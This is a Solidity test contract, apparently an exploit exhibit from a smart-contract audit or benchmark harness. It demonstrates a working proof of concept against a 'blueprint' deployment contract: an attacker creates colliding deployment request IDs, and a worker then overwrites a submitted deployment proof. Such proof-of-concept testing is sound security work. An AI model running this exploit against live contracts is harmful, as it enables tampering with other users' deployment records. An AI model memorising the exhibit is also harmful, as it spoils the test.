// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_185_L14_r1 is ExhibitHarness {
    address internal constant ATTACKER = address(0xA11CE1);
    address internal constant WORKER = address(0xB0B);
    string internal constant PROPOSAL = "proposal";
    string internal constant URL = "app.crestal.network";

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        bytes32 projectId = keccak256("collision-project");
        bytes32 req1;
        bytes32 req2;
        bool secondOk;

        vm.startPrank(ATTACKER);
        req1 = blueprint.createProjectIDAndDeploymentRequest(projectId, PROPOSAL, URL);
        try blueprint.createProjectIDAndDeploymentRequest(projectId, PROPOSAL, URL) returns (bytes32 r) {
            req2 = r;
            secondOk = true;
        } catch {
            secondOk = false;
        }
        vm.stopPrank();

        assertTrue(secondOk, "second colliding deployment request failed");
        assertEq(req1, req2, "request IDs did not collide");

        vm.prank(WORKER);
        blueprint.submitDeploymentRequest(projectId, req1);

        vm.startPrank(WORKER);
        blueprint.submitProofOfDeployment(projectId, req1, "proof1");
        bool secondProofOk;
        try blueprint.submitProofOfDeployment(projectId, req1, "proof2") {
            secondProofOk = true;
        } catch {
            secondProofOk = false;
        }
        vm.stopPrank();

        assertTrue(secondProofOk, "second proof overwrite failed");
        assertEq(blueprint.getDeploymentProof(req1), "proof2", "proof not overwritten");
    }
}
